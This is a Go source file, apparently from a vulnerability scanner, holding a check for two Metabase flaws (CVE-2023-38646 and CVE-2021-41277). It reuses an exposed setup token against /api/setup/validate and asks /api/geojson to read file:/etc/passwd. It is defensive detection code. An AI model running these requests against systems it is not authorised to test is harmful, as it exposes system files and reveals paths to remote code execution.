package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Metabase{}) }

const (
	ruleMetabaseToken   = "app.metabase.cve-2023-38646" //nolint:gosec // a rule ID, not a credential
	ruleMetabaseGeoJSON = "app.metabase.cve-2021-41277"
)

// Metabase checks for CVE-2023-38646 (before 0.46.6.1, 0.45.4.1, 0.44.7.1,
// 0.43.7.2, and their Enterprise 1.x releases): the setup token stays in
// /api/session/properties after setup, and /api/setup/validate still takes
// it, testing a database connection; an H2 connection string there runs
// code, without credentials. Exploited widely since July 2023.
//
// It reads /api/session/properties: on a Metabase that is set up and still
// shows a setup token, it asks /api/setup/validate to test a PostgreSQL
// connection to 127.0.0.1, port 1 (nothing listens; nothing connects).
// "couldn't connect" means the token was taken and the connection tried; a
// fixed Metabase answers "Instance already initialized". Validated on
// 0.46.6 and 0.46.6.1 in test/labs/metabase.
//
// It also checks CVE-2021-41277 (x.33.0 to x.40.4): /api/geojson, which
// needs no credentials, fetches the URL it's given for a custom map,
// file: URLs included. It asks for file:/etc/passwd: a passwd line is the
// finding. Validated on 0.40.4 and 0.40.5 in test/labs/metabase-geojson.
type Metabase struct{}

func (Metabase) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.metabase",
		Name: "Metabase setup token after setup and GeoJSON file read (CVE-2023-38646, CVE-2021-41277)",
		Description: "On a Metabase that is set up and still shows its setup token, has /api/setup/validate test a " +
			"connection to port 1 on the server's loopback: tried rather than refused means the token still unlocks " +
			"database validation, the path to code execution. Nothing connects. And asks /api/geojson for " +
			"file:/etc/passwd (CVE-2021-41277).",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "metabase", "java", "rce"},
		Rules:         []string{ruleMetabaseToken, ruleMetabaseGeoJSON},
	}
}

func (Metabase) Run(ctx context.Context, env *engine.Env) error {
	props := env.Target.ResolveReference(&url.URL{Path: "/api/session/properties"}).String()
	ex, err := env.HTTP.Get(ctx, props)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return nil
	}
	var p struct {
		Token   string `json:"setup-token"`
		SetUp   bool   `json:"has-user-setup"`
		Version struct {
			Tag string `json:"tag"`
		} `json:"version"`
	}
	if json.Unmarshal(ex.Body, &p) != nil || p.Version.Tag == "" {
		return nil // not Metabase
	}
	metabaseGeoJSON(ctx, env, p.Version.Tag)
	if p.Token == "" || !p.SetUp {
		return nil // no token shown, or not set up yet
	}
	validate := env.Target.ResolveReference(&url.URL{Path: "/api/setup/validate"}).String()
	body, _ := json.Marshal(map[string]any{"token": p.Token, "details": map[string]any{
		"engine": "postgres", "details": map[string]any{"host": "127.0.0.1", "port": 1, "dbname": "yawast", "user": "yawast"}}})
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, validate, bytes.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	vx, err := env.HTTP.Do(req)
	if err != nil || bytes.Contains(vx.Body, []byte("already initialized")) ||
		bytes.Contains(vx.Body, []byte("does not match")) || !strings.Contains(string(vx.Body), "couldn't connect") {
		return nil
	}
	ev := vx.Evidence()
	ev.Payload = "setup token " + p.Token + " (from /api/session/properties), postgres 127.0.0.1:1"
	ev.Highlight = "couldn't connect"
	ev.Data = map[string]string{"setup_token": p.Token, "version": p.Version.Tag,
		"shown": "after setup, the exposed setup token was accepted and Metabase tried the database connection; a fixed one refuses (\"Instance already initialized\")"}
	env.Emit(finding.Finding{RuleID: ruleMetabaseToken, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: validate, Method: http.MethodPost, Parameter: "token", ParameterIn: "body"},
		Evidence: ev})
	return nil
}

// metabaseGeoJSON asks /api/geojson for file:/etc/passwd.
func metabaseGeoJSON(ctx context.Context, env *engine.Env, version string) {
	u := env.Target.ResolveReference(&url.URL{Path: "/api/geojson", RawQuery: "url=file:/etc/passwd"}).String()
	ex, err := env.HTTP.Get(ctx, u)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return
	}
	m := passwdLine.Find(ex.Body)
	if m == nil {
		return
	}
	ev := ex.Evidence()
	ev.Payload = "url=file:/etc/passwd"
	ev.Highlight = string(m)
	ev.Data = map[string]string{"version": version, "shown": "/api/geojson fetched file:/etc/passwd for an anonymous request"}
	env.Emit(finding.Finding{RuleID: ruleMetabaseGeoJSON, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: "url", ParameterIn: "query"},
		Evidence: ev})
}
